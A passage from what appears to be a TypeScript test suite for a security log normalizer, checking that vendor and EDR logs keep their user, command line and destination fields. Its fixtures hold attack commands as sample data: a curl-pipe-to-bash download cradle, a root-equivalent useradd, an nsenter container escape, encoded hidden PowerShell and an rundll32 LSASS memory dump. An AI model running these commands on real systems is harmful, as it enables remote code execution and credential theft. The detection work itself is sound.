    ["nxos config", "2026 Aug  3 10:25:00 sw01 %VSHD-5-VSHD_SYSLOG_CONFIG_I: Configured from vty by netadmin on 10.0.0.99@pts/0", "netadmin", ""],
    ["ios aaa", "Aug  3 10:26:00 rtr01 %AAA-4-SERVERDEAD: Attempting AAA authentication for user jdoe from 10.0.0.99 failed", "jdoe", "authentication"],
    ["asa 611102", "Aug  3 10:30:00 asa01 %ASA-6-611102: User authentication failed: IP address: 203.0.113.9, Uname: jdoe", "jdoe", "authentication"],
    ["asa 113019", "Aug  3 10:31:00 asa01 %ASA-4-113019: Group = VPN-Users, Username = jdoe, IP = 203.0.113.9, Session disconnected. Session Type: SSL, Duration: 0h:05m:12s, Reason: User Requested", "jdoe", "vpn"],
  ];
  for (const [n, line, who, cat] of cisco) {
    const r = P(line);
    if (!r) { bad.push(`cisco ${n}: not claimed`); continue; }
    if (r.user !== who) bad.push(`cisco ${n}: the actor is dropped (user=${r.user}, expected ${who})`);
    if (cat && r.category !== cat) bad.push(`cisco ${n}: category=${r.category}, expected ${cat}`);
  }
  const asa611 = P("Aug  3 10:30:00 asa01 %ASA-6-611102: User authentication failed: IP address: 203.0.113.9, Uname: jdoe");
  if (asa611 && asa611.level === "info") bad.push("cisco asa 611102: a rejected credential is level info — below every alerting threshold");

  const fgt = P('date=2026-08-03 time=10:32:00 devname="FG100" devid="FG100D" logid="0101039426" '
    + 'type="event" subtype="vpn" level="alert" vd="root" logdesc="SSL VPN login fail" '
    + 'action="ssl-login-fail" tunneltype="ssl-web" tunnelid=0 remip=203.0.113.9 user="jdoe" '
    + 'reason="sslvpn_login_permission_denied" msg="SSL user failed to logged in"');
  if (!fgt) bad.push("fortigate sslvpn: not claimed");
  else {
    if (fgt.category !== "vpn") bad.push(`fortigate sslvpn: category=${fgt.category}, not vpn — invisible to VPN content`);
    if (fgt.user !== "jdoe") bad.push(`fortigate sslvpn: user dropped (${fgt.user})`);
  }

  ok(bad.length === 0,
    `a rejected VPN credential is categorised vpn and names the account${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ openvpn / pulse / cisco(4 shapes) / fortigate ssl-vpn attribute the failure");
}

// ── 2r. Linux hosts: the forwarded auth record must survive the transport ───
{
  console.log("\n=== Linux/Unix: privilege escalation and SELinux denials keep their fields ===");
  // Everything below worked when the file was read LOCALLY and broke the moment
  // the same host forwarded it — which is the normal enterprise deployment, so
  // the gap was invisible to spot checks. parseSyslog3164 already hands auth
  // daemons to parseAuthLog, but the dispatcher then re-parsed the inner message
  // and preferred ANY non-generic result: a sudo body is nothing but k=v pairs,
  // so kv-generic always won and privilege escalation arrived as category
  // "general" with user NULL. RFC5424 had no auth hand-off at all, so a failed
  // root login was field-identical to a successful publickey login. auditd
  // parsed EXECVE's argv into a local map and emitted none of it, while the
  // post-parse extractor filed the download cradle into fields.userAgent. And
  // parseAuditd claimed every native AVC line, leaving parseSELinuxAVC — 220
  // dispatch steps later — structurally unreachable for its primary source.
  const bad: string[] = [];
  const P = (l: string) => { try { return parseLogLine(l) as any; } catch { return null; } };
  const SUDO = "sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow";

  const local = P("Aug  3 10:00:01 web01 " + SUDO);
  const fwd   = P("<85>Aug  3 10:00:01 web01 " + SUDO);
  if (!local || !fwd) bad.push("sudo: not claimed");
  else {
    if (fwd.user !== local.user) bad.push(`sudo over syslog loses the invoking user (${fwd.user} vs ${local.user} read locally)`);
    if (fwd.category !== "authentication") bad.push(`sudo over syslog: category=${fwd.category}`);
    if (!/\/usr\/bin\/cat \/etc\/shadow/.test(String(fwd.action) + String(fwd.message)))
      bad.push("sudo over syslog: the privileged command is dropped");
  }

  const f5424 = P("<38>1 2026-08-03T10:01:00.000Z web01 sshd 1234 - - Failed password for root from 203.0.113.77 port 51515 ssh2");
  const a5424 = P("<38>1 2026-08-03T10:01:05.000Z web01 sshd 1234 - - Accepted publickey for deploy from 10.10.5.20 port 40000 ssh2: RSA SHA256:abc");
  const sd5424 = P('<38>1 2026-08-03T10:01:10.000Z web01 sshd 1234 - [origin@1234 x="y"] Failed password for root from 203.0.113.77 port 51516 ssh2');
  for (const [n, r] of [["failed", f5424], ["accepted", a5424], ["failed+SD", sd5424]] as [string, any][]) {
    if (!r) { bad.push(`5424 ${n}: not claimed`); continue; }
    if (r.category !== "authentication") bad.push(`5424 ${n}: category=${r.category}, not authentication`);
    if (!r.user) bad.push(`5424 ${n}: no user`);
    if (!r.action) bad.push(`5424 ${n}: no action`);
  }
  if (f5424 && a5424 && f5424.action === a5424.action)
    bad.push("5424: a failed root login is field-identical to a successful publickey login");
  if (f5424 && f5424.user !== "root") bad.push(`5424 failed: user=${f5424.user}, expected root`);
  // The 5424 timestamp is authoritative — the reconstructed 3164-shaped stamp
  // used to reach parseAuthLog must never become the event time.
  if (f5424 && Math.abs(new Date(f5424.timestamp).getTime() - Date.parse("2026-08-03T10:01:00.000Z")) > 1000)
    bad.push(`5424: the envelope timestamp was replaced (${new Date(f5424.timestamp).toISOString()})`);

  const cradle = P('type=EXECVE msg=audit(1754216400.123:456): argc=3 a0="curl" a1="-s" a2="http://198.51.100.9/x.sh | bash"');
  const useradd = P('type=EXECVE msg=audit(1754216401.123:457): argc=4 a0="useradd" a1="-o" a2="-u" a3="0"');
  for (const [n, r, want] of [["cradle", cradle, "curl -s http://198.51.100.9/x.sh | bash"],
                              ["useradd", useradd, "useradd -o -u 0"]] as [string, any, string][]) {
    if (!r) { bad.push(`execve ${n}: not claimed`); continue; }
    if (r.fields?.commandLine !== want) bad.push(`execve ${n}: argv not reconstructed (${r.fields?.commandLine})`);
    if (r.fields?.userAgent) bad.push(`execve ${n}: the command line is filed as a user agent (${r.fields.userAgent})`);
  }
  // auditd hex-encodes any argument containing a space or quote.
  const hexArgs = P('type=EXECVE msg=audit(1754216402.123:460): argc=2 a0="sh" a1=2D63206964');
  if (hexArgs && !/sh -c id/.test(String(hexArgs.fields?.commandLine)))
    bad.push(`execve hex: auditd's hex-encoded argument is not decoded (${hexArgs.fields?.commandLine})`);

  const avcDeny = P('type=AVC msg=audit(1754216402.123:458): avc:  denied  { read } for  pid=1234 comm="nginx" '
    + 'name="shadow" dev="sda1" ino=99 scontext=system_u:system_r:httpd_t:s0 tcontext=system_u:object_r:shadow_t:s0 tclass=file permissive=0');
  const avcOk = P('type=AVC msg=audit(1754216403.123:459): avc:  granted  { read } for  pid=1235 comm="nginx" '
    + 'scontext=system_u:system_r:httpd_t:s0 tcontext=system_u:object_r:httpd_sys_content_t:s0 tclass=file');
  if (!avcDeny || !avcOk) bad.push("selinux avc: not claimed");
  else {
    if (String(avcDeny.parserUsed) !== "selinux-avc") bad.push(`selinux avc: claimed by ${avcDeny.parserUsed}, the specialist is unreachable`);
    if (avcDeny.level === avcOk.level && avcDeny.action === avcOk.action)
      bad.push("selinux avc: a denial is stamped identically to a granted access");
    if (!/httpd_t/.test(String(avcDeny.message)) || !/shadow_t/.test(String(avcDeny.message)))
      bad.push("selinux avc: the security contexts — what the rule keys on — are dropped");
    if (avcDeny.fields?.processName !== "nginx") bad.push("selinux avc: the confining process is dropped");
  }
  // The remote-forwarded form must normalize the same way as the local one.
  const avcNode = P('node=web01 type=AVC msg=audit(1754216402.123:458): avc:  denied  { read } for  pid=1234 comm="nginx" '
    + 'scontext=system_u:system_r:httpd_t:s0 tcontext=system_u:object_r:shadow_t:s0 tclass=file');
  if (avcNode && avcDeny && String(avcNode.parserUsed) !== String(avcDeny.parserUsed))
    bad.push(`selinux avc: the same event normalizes two ways by transport (${avcDeny.parserUsed} vs ${avcNode.parserUsed})`);
  // Non-AVC auditd records must still belong to parseAuditd.
  const syscall = P('type=SYSCALL msg=audit(1754216404.1:461): arch=c000003e syscall=59 success=no exit=-13 uid=1000 comm="cat" exe="/usr/bin/cat" key="exec-watch"');
  if (!syscall || String(syscall.parserUsed) !== "auditd") bad.push(`auditd: a SYSCALL record no longer routes to auditd (${syscall?.parserUsed})`);

  ok(bad.length === 0,
    `forwarded Linux auth, auditd argv and SELinux denials keep their fields${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ sudo-over-syslog / rfc5424 auth / execve argv / selinux avc all normalize");
}

// ── 2s. SaaS/collab: the object that was exposed must be in the event ───────
{
  console.log("\n=== SaaS/collab: what was shared, with whom, and what changed ===");
  // On collaboration platforms the OBJECT is the finding, and each parser below
  // dropped it. GitLab never read the change/from/to triple, so "repo made
  // Public" and "Developer→Owner" both collapsed to the constant strings
  // "Project change" / "User change" — indistinguishable from a rename — and
  // emitted a bare numeric where a name belongs. GitLab's REST API shape (the
  // ONLY route on gitlab.com SaaS, where audit_json.log does not exist) nests
  // everything under `details`, failed the gate and fell through to generic
  // JSON with no user and no action at all. Box read source.name, but Box puts
  // a file's name in source.item_name — only a USER source has .name, which is
  // why the FAILED_LOGIN control worked and hid it — and overwrote the event
  // type with allow/deny, so an open public link was identical to a preview.
  // SharePoint/OneDrive file audit was claimed by parseOffice365 ~44,000 lines
  // earlier, making parseSharePointAudit structurally unreachable.
  const bad: string[] = [];
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };

  const glVis = P({ entity_type: "Project", entity_id: 42, entity_path: "acme/payments", author_id: 3,
    author_name: "Mallory Admin", change: "visibility_level", from: "Private", to: "Public",
    target_id: 42, target_type: "Project", target_details: "acme/payments",
    created_at: "2026-08-03T10:00:00.000Z", ip_address: "203.0.113.5" });
  const glMem = P({ entity_type: "User", entity_id: 77, author_id: 3, author_name: "Mallory Admin",
    change: "access_level", from: "Developer", to: "Owner", target_id: 77, target_type: "User",
    target_details: "bob", created_at: "2026-08-03T10:01:00.000Z", ip_address: "203.0.113.5" });
  for (const [n, r, from, to] of [["visibility", glVis, "Private", "Public"],
                                  ["access_level", glMem, "Developer", "Owner"]] as [string, any, string, string][]) {
    if (!r) { bad.push(`gitlab ${n}: not claimed`); continue; }
    if (!String(r.message).includes(from) || !String(r.message).includes(to))
      bad.push(`gitlab ${n}: the from->to transition is dropped (${r.message})`);
    if (r.level === "info") bad.push(`gitlab ${n}: an escalation is level info`);
  }
  // These two must stay distinguishable, but `action` is the wrong column to
  // read it from: it is a VERDICT vocabulary that a rule groups on, so a coarse
  // verb colliding across different objects is correct — both of these are
  // modifications. What separates them is which property changed and to what,
  // which is what this now requires. (It used to compare the action strings,
  // which passed only because `action` then held free text: "Project change"
  // vs "User change".)
  if (glVis && glMem) {
    const pv = (r: any) => `${r?.fields?.changedProperty ?? ""}->${r?.fields?.newValue ?? ""}`;
    if (pv(glVis) === pv(glMem) || !glVis.fields?.changedProperty || !glMem.fields?.changedProperty)
      bad.push("gitlab: a repo made public and a member promoted to Owner are not distinguishable "
        + `(${pv(glVis)} vs ${pv(glMem)})`);
  }
  if (glMem && !/\bbob\b/.test(String(glMem.message)))
    bad.push("gitlab: the target is a bare numeric id, not the account name — entity pivoting breaks");

  const glRest = P({ id: 21, author_id: 3, entity_id: 42, entity_type: "Project",
    details: { change: "visibility_level", from: "Private", to: "Public", author_name: "Mallory Admin",
      target_id: 42, target_type: "Project", target_details: "acme/payments", ip_address: "203.0.113.5",
      entity_path: "acme/payments" },
    ip_address: "203.0.113.5", author_name: "Mallory Admin", created_at: "2026-08-03T10:00:00.000Z" });
  if (!glRest || String(glRest.parserUsed) !== "gitlab")
    bad.push(`gitlab REST: audit_events API records fall through to ${glRest?.parserUsed}`);
  else if (!glRest.user || !glRest.action) bad.push("gitlab REST: actor or action lost");

  const boxShare = P({ type: "event", event_type: "SHARE", created_at: "2026-08-03T10:00:00-07:00",
    created_by: { type: "user", id: "1", name: "Jane Doe", login: "jane@contoso.com" },
    source: { type: "file", item_type: "file", item_id: "9", item_name: "Q3-Forecast-FINAL.xlsx",
      parent: { type: "folder", name: "Finance" } },
    additional_details: { shared_link: { access: "open", url: "https://app.box.com/s/xyz" } },
    ip_address: "203.0.113.7" });
  const boxDl = P({ type: "event", event_type: "DOWNLOAD", created_at: "2026-08-03T10:02:00-07:00",
    created_by: { type: "user", id: "1", name: "Jane Doe", login: "jane@contoso.com" },
    source: { type: "file", item_type: "file", item_id: "9", item_name: "customer-list.csv" },
    ip_address: "203.0.113.7" });
  if (!boxShare || !boxDl) bad.push("box: not claimed");
  else {
    if (!/Q3-Forecast-FINAL\.xlsx/.test(String(boxShare.message))) bad.push("box: the shared file name is dropped");
    if (!/customer-list\.csv/.test(String(boxDl.message))) bad.push("box: the downloaded file name is dropped");
    if (boxShare.action !== "SHARE") bad.push(`box: the event type is overwritten with a verdict (${boxShare.action})`);
    if (boxShare.action === boxDl.action) bad.push("box: a share and a download carry the same action");
    if (boxShare.level === "info") bad.push("box: an open public link is level info");
  }
  // A user-source event still works — this is the control that hid the defect.
  const boxFail = P({ type: "event", event_type: "FAILED_LOGIN", created_at: "2026-08-03T10:03:00-07:00",
    created_by: { type: "user", id: "2", name: "Unknown User", login: "mallory@evil.test" }, ip_address: "203.0.113.9" });
  if (boxFail && boxFail.level !== "warn") bad.push("box: a failed login is no longer warn");

  const spLink = P({ CreationTime: "2026-08-03T10:00:00", Id: "g1", Operation: "AnonymousLinkCreated",
    RecordType: 14, Workload: "SharePoint", ClientIP: "203.0.113.44", UserId: "jdoe@contoso.com",
    SiteUrl: "https://contoso.sharepoint.com/sites/Finance/",
    ObjectId: "https://contoso.sharepoint.com/sites/Finance/Shared Documents/Q3.xlsx",
    SourceFileName: "Q3.xlsx", ItemType: "File",
    TargetUserOrGroupName: "mallory@evil.test", TargetUserOrGroupType: "Guest" });
  const odDl = P({ CreationTime: "2026-08-03T10:05:00", Id: "g2", Operation: "FileDownloaded",
    RecordType: 6, Workload: "OneDrive", ClientIP: "203.0.113.44", UserId: "jdoe@contoso.com",
    ObjectId: "https://contoso-my.sharepoint.com/personal/jdoe/Documents/customer-list.csv",
    SourceFileName: "customer-list.csv", ItemType: "File",
    SiteUrl: "https://contoso-my.sharepoint.com/personal/jdoe/" });
  for (const [n, r, file] of [["anonymous link", spLink, "Q3.xlsx"], ["onedrive download", odDl, "customer-list.csv"]] as [string, any, string][]) {
    if (!r) { bad.push(`sharepoint ${n}: not claimed`); continue; }
    if (String(r.parserUsed) !== "sharepoint-audit") bad.push(`sharepoint ${n}: claimed by ${r.parserUsed} — the specialist is unreachable`);
    if (r.category === "authentication") bad.push(`sharepoint ${n}: a file event is categorised authentication`);
    if (!String(r.message).includes(file)) bad.push(`sharepoint ${n}: the file that was exposed is dropped`);
  }
  if (spLink) {
    if (!/mallory@evil\.test/.test(String(spLink.message))) bad.push("sharepoint: the external recipient is dropped");
    if (spLink.level === "info") bad.push("sharepoint: an anonymous link to a guest is level info");
  }
  // Non-SharePoint Unified Audit records must still reach parseOffice365.
  const aad = P({ CreationTime: "2026-08-03T10:06:00", Id: "g3", Operation: "UserLoggedIn",
    RecordType: 15, Workload: "AzureActiveDirectory", ClientIP: "203.0.113.44", UserId: "jdoe@contoso.com" });
  if (!aad || String(aad.parserUsed) !== "office365")
    bad.push(`office365: a non-SharePoint unified-audit record no longer routes to office365 (${aad?.parserUsed})`);

  ok(bad.length === 0,
    `SaaS events name the object, the recipient and what changed${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ gitlab(log+REST) / box / sharepoint / onedrive keep the object and the change");
}

// ── 2t. Falco: the workload, the actor and the far end of the connection ────
{
  console.log("\n=== container runtime: which workload, whose identity, where it dialled ===");
  // Falco's k8saudit plugin is the primary Kubernetes runtime detection source,
  // and its actor lives under ka.* — none of which was read, so "Create
  // Privileged Pod" stored as "a privileged pod was created somewhere by
  // someone": no identity to pivot to, no namespace to scope. On the syscall
  // side `hostname` was set to the CONTAINER name, so asset correlation and
  // UEBA bound the alert to a host that does not exist, while container.id,
  // pod and namespace — what you need to answer "which workload" and to
  // contain it — were absent. And fd.rip, the REMOTE endpoint, was written
  // into sourceIp: an outbound connection reported the C2 address as its
  // source, and destinationIp, which threat-intel enrichment and egress
  // correlation key on, was never populated at all.
  const bad: string[] = [];
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };

  const kaudit = P({ rule: "Create Privileged Pod", priority: "Critical",
    time: "2026-08-03T14:14:00.000000000Z", source: "k8s_audit", hostname: "falco-7xk2m",
    output: "14:14:00.000000000: Critical Pod started with privileged container",
    tags: ["T1610", "container", "mitre_privilege_escalation"],
    output_fields: { "ka.auth.decision": "allow", "ka.response.code": 201, "ka.target.name": "bad-pod",
      "ka.target.namespace": "production", "ka.target.resource": "pods", "ka.verb": "create",
      "ka.user.name": "system:serviceaccount:kube-system:attacker", "jevt.time": "14:14:00.000000000" } });
  if (!kaudit) bad.push("falco k8s_audit: not claimed");
  else {
    if (!kaudit.user) bad.push("falco k8s_audit: no actor — the alert cannot be pivoted to an identity");
    if (!/production/.test(String(kaudit.message))) bad.push("falco k8s_audit: no namespace — the alert cannot be scoped");
    if (kaudit.fields?.namespace !== "production") bad.push(`falco k8s_audit: namespace not in fields (${kaudit.fields?.namespace})`);
    if (kaudit.fields?.podName !== "bad-pod") bad.push("falco k8s_audit: the target pod is dropped");
  }

  const escape = P({ rule: "Namespace escape nsenter", priority: "Critical",
    time: "2026-08-03T14:30:00.000000000Z", source: "syscall", hostname: "ip-10-42-7-19.ec2.internal",
    output: "14:30:00.000000000: Critical Namespace escape via nsenter", tags: ["T1611"],
    output_fields: { "container.id": "c1d2e3f40506", "container.name": "payments",
      "k8s.ns.name": "finance", "k8s.pod.name": "payments-7c9d-abc",
      "proc.cmdline": "nsenter -t 1 -m -u -i -n /bin/bash", "proc.name": "nsenter",
      "user.name": "root", "user.uid": 0 } });
  if (!escape) bad.push("falco syscall: not claimed");
  else {
    if (escape.hostname !== "ip-10-42-7-19.ec2.internal")
      bad.push(`falco: hostname is the container, not the node (${escape.hostname}) — per-node baselining is wrong`);
    if (escape.fields?.containerId !== "c1d2e3f40506") bad.push("falco: container id dropped — the workload cannot be contained");
    if (escape.fields?.namespace !== "finance" || escape.fields?.podName !== "payments-7c9d-abc")
      bad.push("falco: pod/namespace dropped");
    if (!/nsenter -t 1/.test(String(escape.fields?.commandLine)))
      bad.push("falco: the command line an escape rule keys on is not in fields.commandLine");
  }

  const outbound = P({ rule: "Unexpected outbound connection destination", priority: "Warning",
    time: "2026-08-03T14:12:09.410221000Z", source: "syscall", hostname: "ip-10-42-7-19.ec2.internal",
    output: "14:12:09.410221000: Warning Unexpected outbound connection destination",
    output_fields: { "container.id": "c1d2e3f40506", "container.name": "api", "evt.type": "connect",
      "fd.lport": 44122, "fd.proto": "tcp", "fd.rip": "45.77.12.9", "fd.rport": 443,
      "fd.sip": "10.42.9.5", "fd.type": "ipv4", "k8s.ns.name": "default", "k8s.pod.name": "api-1",
      "proc.name": "curl", "user.name": "root" } });
  if (!outbound) bad.push("falco outbound: not claimed");
  else {
    if (outbound.destinationIp !== "45.77.12.9")
      bad.push(`falco outbound: the remote endpoint never reaches destinationIp (${outbound.destinationIp}) — no IOC match can fire`);
    if (outbound.sourceIp === "45.77.12.9")
      bad.push("falco outbound: the C2 address is stored as the SOURCE of the event");
    if (outbound.sourceIp !== "10.42.9.5") bad.push(`falco outbound: the container's own address is lost (${outbound.sourceIp})`);
    if (outbound.port !== 443) bad.push(`falco outbound: the remote port is dropped (${outbound.port})`);
  }

  ok(bad.length === 0,
    `Falco alerts name the workload, the actor and the far end${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ falco k8s_audit actor / node vs container / outbound destination all resolved");
}

// ── 2u. Flow and NDR: the 5-tuple and the detection identity ───────────────
{
  console.log("\n=== netflow/NDR: the far end, and which detection actually fired ===");
  // nfdump's DEFAULT `-o line` output puts Proto third, before the Src->Dst
  // pair, but the dispatch gate demanded the proto token to the RIGHT of the
  // arrow — so branch 1 of parseNetFlow, the branch written for that exact
  // format, was dead code and every text-export flow fell to the raw fallback.
  // parseNetflowB169Json claimed anything with a nested `netflow` object but
  // read only FLAT top-level keys, so the Logstash netflow codec and the Elastic
  // Filebeat netflow module produced a completely EMPTY event — worse than not
  // claiming, since the generic fallback would at least have left the payload in
  // `message`. Zeek's notice.log — the alert-bearing log type — never got its
  // `note` or `msg` into the message, and Notice::ACTION_LOG (a constant Zeek
  // sets on essentially every notice) shadowed `note` in `action`, so every
  // notice normalized to the same string. Darktrace read the model from
  // `threat.name`, but the /modelbreaches API puts it at model.then.name, so
  // every breach read the fallback literal "anomaly".
  const bad: string[] = [];
  const P = (l: string) => { try { return parseLogLine(l) as any; } catch { return null; } };
  const J = (o: any) => P(JSON.stringify(o));

  // nfdump default order: Date Duration Proto Src:Port -> Dst:Port Packets Bytes Flows
  const nfd = P("2026-06-02 22:00:00.123     0.512 TCP       10.4.2.15:49234 ->    203.0.113.77:445        14     2100     1");
  if (!nfd || String(nfd.parserUsed) !== "netflow") bad.push(`nfdump: default -o line output reaches ${nfd?.parserUsed}, not netflow`);
  else {
    if (nfd.destinationIp !== "203.0.113.77") bad.push(`nfdump: no destination IP (${nfd.destinationIp})`);
    if (nfd.port !== 445) bad.push(`nfdump: no destination port (${nfd.port})`);
    if (nfd.protocol !== "tcp") bad.push(`nfdump: no protocol (${nfd.protocol})`);
  }
  // The alternate order must keep working.
  const nfa = P("2026-06-02 22:00:00.123 10.4.2.15:49234 -> 203.0.113.77:445 TCP 14 2100");
  if (!nfa || String(nfa.parserUsed) !== "netflow" || nfa.destinationIp !== "203.0.113.77")
    bad.push(`nfdump: the alternate (proto-after-arrow) order regressed (${nfa?.parserUsed})`);

  const nf9 = J({ "@timestamp": "2026-08-03T10:00:00.000Z", host: "10.1.1.1",
    netflow: { version: 9, ipv4_src_addr: "10.4.2.15", ipv4_dst_addr: "203.0.113.77",
      l4_src_port: 49234, l4_dst_port: 445, protocol: 6, in_pkts: 14, in_bytes: 2100 } });
  if (!nf9) bad.push("netflow json: not claimed");
  else {
    if (nf9.sourceIp !== "10.4.2.15" || nf9.destinationIp !== "203.0.113.77")
      bad.push(`netflow json: nested netflow.* addresses not read (${nf9.sourceIp} -> ${nf9.destinationIp})`);
    if (nf9.port !== 445) bad.push(`netflow json: nested l4_dst_port not read (${nf9.port})`);
    if (!nf9.message) bad.push("netflow json: the event is emitted with an empty message — worse than not claiming it");
  }

  const scan = J({ _path: "notice", _system_name: "sensor01", ts: 1754216400.1, uid: "C1",
    note: "Scan::Port_Scan", msg: "203.0.113.77 scanned at least 15 unique ports of host 10.4.2.15 in 0m1s",
    src: "203.0.113.77", dst: "10.4.2.15", p: 445, proto: "tcp", actions: ["Notice::ACTION_LOG"] });
  const cert = J({ _path: "notice", _system_name: "sensor01", ts: 1754216401.1, uid: "C2",
    note: "SSL::Invalid_Server_Cert", msg: "SSL certificate validation failed with (self signed certificate)",
    sub: "CN=evil.test", src: "10.4.2.15", dst: "203.0.113.77", p: 443, proto: "tcp",
    actions: ["Notice::ACTION_LOG"] });
  if (!scan || !cert) bad.push("zeek notice: not claimed");
  else {
    if (scan.message === cert.message) bad.push("zeek notice: every notice normalizes to the same message");
    if (scan.action === cert.action) bad.push(`zeek notice: actions[] shadows the notice name (both action=${scan.action})`);
    if (scan.action !== "Scan::Port_Scan") bad.push(`zeek notice: the notice name is not the action (${scan.action})`);
    if (!/self signed certificate/.test(String(cert.message)))
      bad.push("zeek notice: msg — the description carrying the indicator that hit — is discarded");
    if (scan.sourceIp !== "203.0.113.77" || scan.destinationIp !== "10.4.2.15")
      bad.push(`zeek notice: src/dst not read (${scan.sourceIp} -> ${scan.destinationIp})`);
  }
  // A conn record must keep conn_state as its action, not the notice branch.
  const conn = J({ _path: "conn", _system_name: "sensor01", ts: 1754216402.1, uid: "C3",
    "id.orig_h": "10.4.2.15", "id.resp_h": "203.0.113.77", "id.resp_p": 443, proto: "tcp", conn_state: "REJ" });
  if (conn && conn.action !== "REJ") bad.push(`zeek conn: conn_state is no longer the action (${conn.action})`);

  const beacon = J({ pbid: 12345, score: 0.92, time: 1754216400000,
    model: { then: { name: "Compromise / Beaconing to Rare Endpoint", uuid: "u1", pid: 77 } },
    device: { did: 42, hostname: "wks-042", ip: "10.4.2.15" }, destinationIp: "45.77.12.9" });
  const smb = J({ pbid: 12346, score: 0.92, time: 1754216401000,
    model: { then: { name: "Device / Anomalous SMB Session", uuid: "u2", pid: 78 } },
    device: { did: 42, hostname: "wks-042", ip: "10.4.2.15" } });
  if (!beacon || !smb) bad.push("darktrace: not claimed");
  else {
    if (beacon.message === smb.message) bad.push("darktrace: every model breach produces an identical message");
    if (!/Beaconing to Rare Endpoint/.test(String(beacon.message)))
      bad.push(`darktrace: the model name — the detection identity — is dropped (${beacon.message})`);
    if (beacon.destinationIp !== "45.77.12.9") bad.push(`darktrace: the breach destination is never emitted (${beacon.destinationIp})`);
  }

  ok(bad.length === 0,
    `flow records keep the 5-tuple and NDR alerts keep their identity${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ nfdump(both orders) / nested netflow json / zeek notice / darktrace all resolve");
}

// ── 2v. EDR: the command line, the device and the prevention verdict ───────
{
  console.log("\n=== EDR: what ran, where it ran, and whether it was stopped ===");
  // The command line is the single highest-value EDR field, and it was NULL in
  // storage for the three biggest sources — Microsoft Defender for Endpoint,
  // Carbon Black Cloud and Cortex XDR all name it with a PREFIX
  // (ProcessCommandLine / process_cmdline / actor_process_command_line), and
  // _kvMatch's `(?:\b|")` anchor cannot reach inside a prefixed key: there is no
  // word boundary between "Process" and "CommandLine". logNormalizer maps
  // fields.commandLine onto the CommandLine alias that populates
  // normalized_payload, so every encoded-PowerShell / LOLBin / LotL rule matched
  // nothing on those three. The MDE /api/alerts payload named its machine
  // computerDnsName, which the parser did not read, so a credential-dumping
  // alert had no host to isolate. CrowdStrike's DetectionSummaryEvent was
  // claimed by the generic parseEDRJson ~46,000 lines ahead of its own parser,
  // so the PREVENTION VERDICT never reached `action`. And BeyondTrust writes
  // "Denied", which /deny/ does not match — deny vs deni.
  const bad: string[] = [];
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };
  const ENC = "powershell.exe -nop -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA";

  const mde = P({ Timestamp: "2026-08-03T10:00:00.0000000Z", DeviceId: "d1",
    DeviceName: "fin-ws-014.corp.local", ActionType: "ProcessCreated", FileName: "powershell.exe",
    SHA256: "a".repeat(64), ProcessCommandLine: ENC, AccountName: "jsmith", AccountDomain: "CORP",
    InitiatingProcessFileName: "WINWORD.EXE",
    InitiatingProcessCommandLine: '"WINWORD.EXE" /q "C:\\Users\\jsmith\\Downloads\\invoice.docm"' });
  const cb = P({ type: "endpoint.event.procstart", device_name: "FIN-WS-014",
    device_external_ip: "203.0.113.9", process_name: "powershell.exe",
    process_cmdline: "powershell.exe -enc SQBFAFgA", process_username: "CORP\\jsmith",
    parent_cmdline: "C:\\Program Files\\Microsoft Office\\WINWORD.EXE", parent_name: "winword.exe",
    org_key: "ABC" });
  const cx = P({ alert_id: "12345", severity: "high", name: "Suspicious PowerShell", category: "Execution",
    endpoint_id: "e1", host_name: "FIN-WS-014",
    actor_process_command_line: "powershell.exe -nop -enc SQBFAFgA",
    actor_process_image_name: "powershell.exe", actor_process_image_sha256: "c".repeat(64),
    user_name: "CORP\\jsmith", mitre_technique_id_and_name: ["T1059.001 - PowerShell"] });
  for (const [n, r, needle] of [["defender", mde, "-EncodedCommand"], ["carbonblack", cb, "-enc"],
                                ["cortex", cx, "-enc"]] as [string, any, string][]) {
    if (!r) { bad.push(`${n}: not claimed`); continue; }
    if (!r.fields?.commandLine) bad.push(`${n}: fields.commandLine is NULL — every LOLBin rule matches nothing`);
    else if (!String(r.fields.commandLine).includes(needle)) bad.push(`${n}: wrong command line (${r.fields.commandLine})`);
  }
  // The ACTING process, never the initiating parent, must win the commandLine slot.
  if (mde && /invoice\.docm/.test(String(mde.fields?.commandLine)))
    bad.push("defender: the INITIATING parent's command line was stored as the event's command line");
  if (mde && mde.fields?.parentProcess !== "WINWORD.EXE")
    bad.push(`defender: the initiating parent is dropped (${mde.fields?.parentProcess})`);

  const alert = P({ id: "da637869542298317950_-1234567890", incidentId: 99,
    title: "Suspicious credential dumping activity", severity: "High", status: "New",
    category: "CredentialAccess", detectionSource: "WindowsDefenderAtp",
    computerDnsName: "fin-ws-014.corp.local", mitreTechniques: ["T1003.001"],
    evidence: [{ entityType: "File", fileName: "rundll32.exe", sha256: "d".repeat(64) },
               { entityType: "User", accountName: "jsmith", domainName: "CORP" }] });
  if (!alert) bad.push("mde alert: not claimed");
  else {
    if (alert.hostname !== "fin-ws-014.corp.local")
      bad.push(`mde alert: no device to isolate (hostname=${alert.hostname})`);
    if (!alert.action) bad.push("mde alert: the alert status never reaches action");
    if (!(alert.iocs || []).some((i: string) => /^sha256:d{64}$/.test(i)))
      bad.push("mde alert: evidence[].sha256 never becomes an IOC — hash pivots miss it");
  }

  const cs = P({ metadata: { customerIDString: "cid", offset: 1, eventType: "DetectionSummaryEvent",
      eventCreationTime: 1754216400000 },
    event: { ProcessStartTime: 1754216390, ComputerName: "FIN-WS-014", UserName: "CORP\\jsmith",
      DetectName: "Credential Theft via LSASS Memory Dump", Severity: 8, SeverityName: "Critical",
      FileName: "rundll32.exe", CommandLine: "rundll32.exe comsvcs.dll, MiniDump 624 C:\\temp\\l.dmp full",
      SHA256String: "e".repeat(64), LocalIP: "10.20.30.40",
      PatternDispositionDescription: "Prevention, process killed.", PatternDispositionValue: 2048,
